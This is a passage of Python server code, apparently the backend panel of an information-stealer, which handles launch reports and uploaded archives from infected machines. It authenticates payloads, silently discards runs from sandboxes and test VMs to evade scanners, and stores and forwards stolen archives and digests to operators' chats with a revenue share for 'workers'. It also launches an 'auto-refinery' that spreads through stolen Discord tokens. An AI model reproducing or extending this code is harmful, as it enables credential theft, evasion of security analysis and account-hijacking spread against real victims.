            if not probe or await self._db.get_build(probe) is None:
                log.warning(
                    "/report rejected: api=%r build=%r host=%r",
                    str(body.get("api", ""))[:6],
                    probe,
                    str(body.get("host", ""))[:32],
                )
                return web.json_response({"ok": False, "error": "auth"}, status=403)

        build_id = str(body.get("build", ""))
        host = str(body.get("host", ""))[:128]
        user = str(body.get("user", ""))[:128]
        label = str(body.get("label", "")) or await self._label_for(build_id)
        owner = await self._owner_for(build_id)
        percent, row_owner, targets = await self._route(owner)
        ip = self._client_ip(request)

        flood = await self._flooded(ip)
        if flood:
            log.info("start dropped (flood): %s build=%s", flood, build_id)
            return web.json_response({"ok": True})

        junk = await self._junk_known(host, user)
        if junk is None:
            junk = self._junk(None, host, user, self._fingerprint(body))
        if junk:
            # Test VM: the payload gets "ok" so it never retries, nothing reaches
            # a chat, and the reason stays in collector.log.
            log.info("junk /report dropped: %s build=%s host=%s", junk, build_id, host)
            await self._remember_junk(host, user, junk)
            return web.json_response({"ok": True})

        repeat = await self._repeat(build_id, host, user, "start")
        if repeat:
            log.info("start dropped (repeat): %s build=%s", repeat, build_id)
            return web.json_response({"ok": True})

        await self._db.add_log(
            "start",
            build_id,
            host,
            user,
            label,
            owner=row_owner,
            percent=percent,
            worker=owner if percent else 0,
            ip=ip,
            held=self._settings.notify_only_with_data,
        )
        await self._db.bump_runs(build_id)

        if self._settings.notify_only_with_data:
            # The card is held until an upload with real data lands: a scanner
            # that runs the sample and gets nothing must never wake anyone.
            log.info("start held: build=%s host=%s user=%s", build_id, host, user)
            await self._db.purge_held()
            return web.json_response({"ok": True})

        text = LOG_START.format(
            label=label, build=build_id, host=host, user=user, time=_now()
        )
        if percent:
            text += LOG_PERCENT_START.format(who=await self._worker_label(owner))

        await self._broadcast(text, targets=targets)
        if percent:
            # Start is the one event the worker keeps; uploads stay admin-only.
            await self._worker_start_notice(owner, label, host)
        return web.json_response({"ok": True})

    async def handle_upload(self, request: web.Request) -> web.Response:
        try:
            form = await request.post()
        except Exception:  # noqa: BLE001
            return web.json_response({"ok": False, "error": "bad form"}, status=400)

        if str(form.get("api", "")) != self._settings.api_secret:
            log.warning(
                "/upload rejected: api=%r build=%r host=%r len=%s",
                str(form.get("api", ""))[:6],
                str(form.get("build", ""))[:32],
                str(form.get("host", ""))[:32],
                request.headers.get("Content-Length", "?"),
            )
            return web.json_response({"ok": False, "error": "auth"}, status=403)

        field = form.get("file")
        if field is None or not hasattr(field, "file"):
            log.warning("/upload rejected: no file field, keys=%s", list(form.keys()))
            return web.json_response({"ok": False, "error": "no file"}, status=400)

        build_id = str(form.get("build", ""))
        host = str(form.get("host", ""))[:128]
        user = str(form.get("user", ""))[:128]
        summary = str(form.get("summary", ""))[:512]
        label = str(form.get("label", "")) or await self._label_for(build_id)
        owner = await self._owner_for(build_id)
        percent, row_owner, targets = await self._route(owner)
        ip = self._client_ip(request)

        stamp = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        safe_host = "".join(c for c in host if c.isalnum() or c in "-_")[:16] or "host"
        target = self._settings.uploads_dir / f"{stamp}_{safe_host}_{build_id or 'x'}.zip"
        # Two uploads in the same second must not overwrite each other: the junk
        # filter deletes its file after the write, and it would take a real
        # archive with it.
        serial = 1
        while target.exists():
            target = target.with_name(
                f"{stamp}_{safe_host}_{build_id or 'x'}_{serial}.zip"
            )
            serial += 1

        data = field.file.read(MAX_UPLOAD)
        target.write_bytes(data)

        junk = await self._junk_known(host, user)
        if junk is None:
            junk = self._junk(target, host, user, self._fingerprint(form))
        if junk:
            # Empty archive / sandbox: the file is deleted so uploads/ does not
            # fill with noise, and the panel says nothing to anyone.
            log.info("junk /upload dropped: %s build=%s size=%d", junk, build_id, len(data))
            await self._remember_junk(host, user, junk)
            try:
                target.unlink(missing_ok=True)
            except OSError:
                pass
            return web.json_response({"ok": True})

        repeat = await self._repeat(build_id, host, user, "upload")
        if repeat:
            log.info("upload dropped (repeat): %s build=%s", repeat, build_id)
            try:
                target.unlink(missing_ok=True)
            except OSError:
                pass
            return web.json_response({"ok": True})

        report = extract_report(target, target.with_suffix(".txt"))
        if report is None:
            # Older payloads ship no digest: the panel writes one from the archive
            # so every upload log always has a readable .txt next to it.
            header = (
                "ollie digest (сгенерирован панелью)\n"
                f"build: {build_id}\n"
                f"label: {label}\n"
                f"host:  {host}\n"
                f"user:  {user}\n"
                f"time:  {_now()}"
            )
            report = synthesize_report(target, target.with_suffix(".txt"), header)

        if self._settings.notify_only_with_data:
            # The start card was held; the first upload with real data releases
            # it, stamped with the real launch time, right before the archive.
            first_upload = (
                await self._db.count_logs(
                    build_id=build_id, event="upload", host=host, user=user
                )
                == 0
            )
            start = await self._db.last_start(build_id, host, user) if first_upload else None
            if start is not None:
                text = LOG_START.format(
                    label=start["text"] or label,
                    build=build_id,
                    host=host,
                    user=user,
                    time=_fmt_ts(int(start["ts"])),
                )
                if percent:
                    text += LOG_PERCENT_START.format(
                        who=await self._worker_label(owner)
                    )
                await self._broadcast(text, targets=targets)
                if percent:
                    await self._worker_start_notice(owner, label, host)
                await self._db.release_start(build_id, host, user)

        log_id = await self._db.add_log(
            "upload",
            build_id,
            host,
            user,
            f"{summary} | {target.name}" + (f" | {report.name}" if report else ""),
            owner=row_owner,
            percent=percent,
            worker=owner if percent else 0,
            ip=ip,
        )

        text = LOG_UPLOAD.format(
            label=label,
            build=build_id,
            host=host,
            user=user,
            size=human_size(len(data)),
            time=_now(),
        )
        if summary:
            text += f"\n<code>{summary}</code>"
        if report is not None:
            text += f"\n\nТекст: <code>{report.name}</code> ({human_size(report.stat().st_size)})"

        # A percent log is a card an admin has to claim: the take button rides
        # on the first document, and the claim is what wakes the worker.
        markup = None
        if percent and log_id:
            text += LOG_PERCENT_WORKER.format(who=await self._worker_label(owner))
            markup = keyboards.percent_take(log_id)

        # Archive first — it is the deliverable; the digest rides behind it.
        await self._broadcast(text, documents=[target], targets=targets, markup=markup)
        if report is not None:
            await self._broadcast(
                f"📄 Текстовая сводка к архиву <code>{target.name}</code>",
                documents=[report],
                targets=targets,
            )

        # Auto-refinery: parse the archive, post the paste, spread through
        # stolen Discord tokens when enabled. Runs in the background — the
        # grabber's upload answer must not wait for a Discord campaign.
        if log_id:
            asyncio.create_task(
                refinery.process_upload(
                    self._db,
                    self._bot,
                    self._settings,
                    target,
                    log_id=log_id,
                    owner=row_owner,
                    host=host,
                    user=user,
                    targets=targets,
                )
            )
        return web.json_response({"ok": True})
